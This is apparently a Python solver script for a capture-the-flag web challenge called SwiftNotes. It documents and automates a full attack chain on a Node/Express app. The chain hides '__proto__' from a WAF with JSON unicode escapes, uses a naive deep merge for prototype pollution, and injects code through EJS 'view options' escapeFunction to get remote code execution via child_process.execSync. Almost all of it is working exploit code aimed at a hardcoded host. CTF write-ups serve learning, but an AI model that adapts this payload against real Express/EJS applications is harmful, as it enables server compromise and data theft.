#!/usr/bin/env python3
"""SwiftNotes (CNCC web, 144.217.91.111:3000) — verified solver.

Chain:
  1. WAF blocks the literal "__proto__" anywhere in the request body.
     JSON unicode escapes (\\u005f\\u005fproto\\u005f\\u005f) decode to
     "__proto__" inside JSON.parse but are invisible to the WAF.
  2. /api/settings does merge(user.settings, req.body) with a naive
     recursive, for-in based deep merge.  The "__proto__" key makes the
     recursion write into Object.prototype -> global prototype pollution.
  3. The polluted key "view options" is picked up by EJS via
     data.settings['view options'] (Express passes app settings as
     `settings` to the template).  With {client:true, escapeFunction:"..."}
     EJS 3.1.x prepends
         escapeFn = escapeFn || <escapeFunction.toString()>;
     to the compiled Function source -> attacker JS source injection,
     i.e. RCE inside the Node process.
  4. The injected code runs `cat /data/flag.txt`, stores the output in
     locals.settings.cmd, and the /settings page renders the settings
     object, leaking the flag in the response.

Note: the pollution POST itself returns HTTP 500 because the polluted
"view options" object makes the for-in merge recurse into itself
(RangeError).  The pollution has already been written at that point, so
the 500 is expected and harmless.

Usage:
    python3 solve.py [host] [port]
"""
import http.client
import http.cookiejar
import json
import random
import re
import sys
import time
import urllib.parse

HOST = sys.argv[1] if len(sys.argv) > 1 else "144.217.91.111"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 3000

REMOTE_CMD = "cat /data/flag.txt"
FLAG_RE = re.compile(r"CTF\{[^}\n]{1,200}\}")


class Client:
    def __init__(self, host, port):
        self.host = host
        self.port = port
        self.jar = http.cookiejar.CookieJar()

    def _store(self, raw_headers):
        for k, v in raw_headers:
            if k.lower() != "set-cookie":
                continue
            name, _, rest = v.partition("=")
            self.jar.set_cookie(http.cookiejar.Cookie(
                version=0, name=name.strip(), value=rest.split(";")[0],
                port=None, port_specified=False, domain=self.host,
                domain_specified=True, domain_initial_dot=False, path="/",
                path_specified=True, secure=False, expires=None, discard=True,
                comment=None, comment_url=None, rest={}, rfc2109=False))

    def request(self, method, path, body=None, ctype=None, retries=12):
        last = (0, "")
        for _ in range(retries):
            conn = http.client.HTTPConnection(self.host, self.port, timeout=20)
            headers = {"User-Agent": "swiftnotes-solver/1.0", "Connection": "close"}
            cookies = "; ".join(f"{c.name}={c.value}" for c in self.jar)
            if cookies:
                headers["Cookie"] = cookies
            data = None
            if body is not None:
                headers["Content-Type"] = ctype or "application/x-www-form-urlencoded"
                data = body if isinstance(body, bytes) else body.encode()
            try:
                conn.request(method, path, body=data, headers=headers)
                r = conn.getresponse()
                text = r.read().decode("utf-8", "replace")
                self._store(r.getheaders())
                last = (r.status, text)
                # 429 = openresty rate limit (~10 req / 30 s); 502-504 = app flap.
                if r.status == 429:
                    time.sleep(15)
                    continue
                if r.status in (502, 503, 504):
                    time.sleep(3)
                    continue
                return last
            except OSError as e:
                last = (0, repr(e))
                time.sleep(2)
            finally:
                conn.close()
        return last


def build_payload(cmd):
    """Build the JSON body that pollutes Object.prototype['view options'].

    The literal "__proto__" is written with \\u005f escapes so the WAF does
    not match it, while JSON.parse still produces the "__proto__" key.
    """
    js = (
        "0;"
        "escapeFn=function(s){return s==null?'':String(s)};"
        "try{var cp=process.mainModule.require('child_process');"
        "locals.settings.cmd=cp.execSync(" + json.dumps(cmd) + ").toString()}"
        "catch(e){locals.settings.cmd='E:'+e};"
        "1"
    )
    proto_key = "\\u005f\\u005fproto\\u005f\\u005f"
    inner = {"view options": {"client": True, "escapeFunction": js}}
    return '{"' + proto_key + '":' + json.dumps(inner) + "}"


def attempt(client):
    user = "sn%d" % random.randint(100000, 999999)
    st, _ = client.request("POST", "/register",
                           urllib.parse.urlencode({"username": user, "password": "pw"}))
    if st != 302:
        return None, "register failed: %s" % st
    time.sleep(1.2)

    st, body = client.request("POST", "/api/settings", build_payload(REMOTE_CMD),
                              "application/json")
    # 200 or 500 are both fine: pollution is applied before the recursive
    # self-merge blows the stack.
    if st not in (200, 500):
        return None, "pollution request blocked/failed: %s %s" % (st, body[:120])
    time.sleep(1.2)

    st, body = client.request("GET", "/settings")
    if st != 200:
        return None, "settings render failed: %s" % st
    m = FLAG_RE.search(body)
    if not m:
        return None, "no flag in rendered settings"
    return m.group(0), None


def main():
    client = Client(HOST, PORT)
    for i in range(1, 4):
        flag, err = attempt(client)
        if flag:
            print("[+] FLAG: %s" % flag)
            return 0
        print("[-] attempt %d: %s" % (i, err), file=sys.stderr)
        time.sleep(5)
    print("[-] failed to recover flag", file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
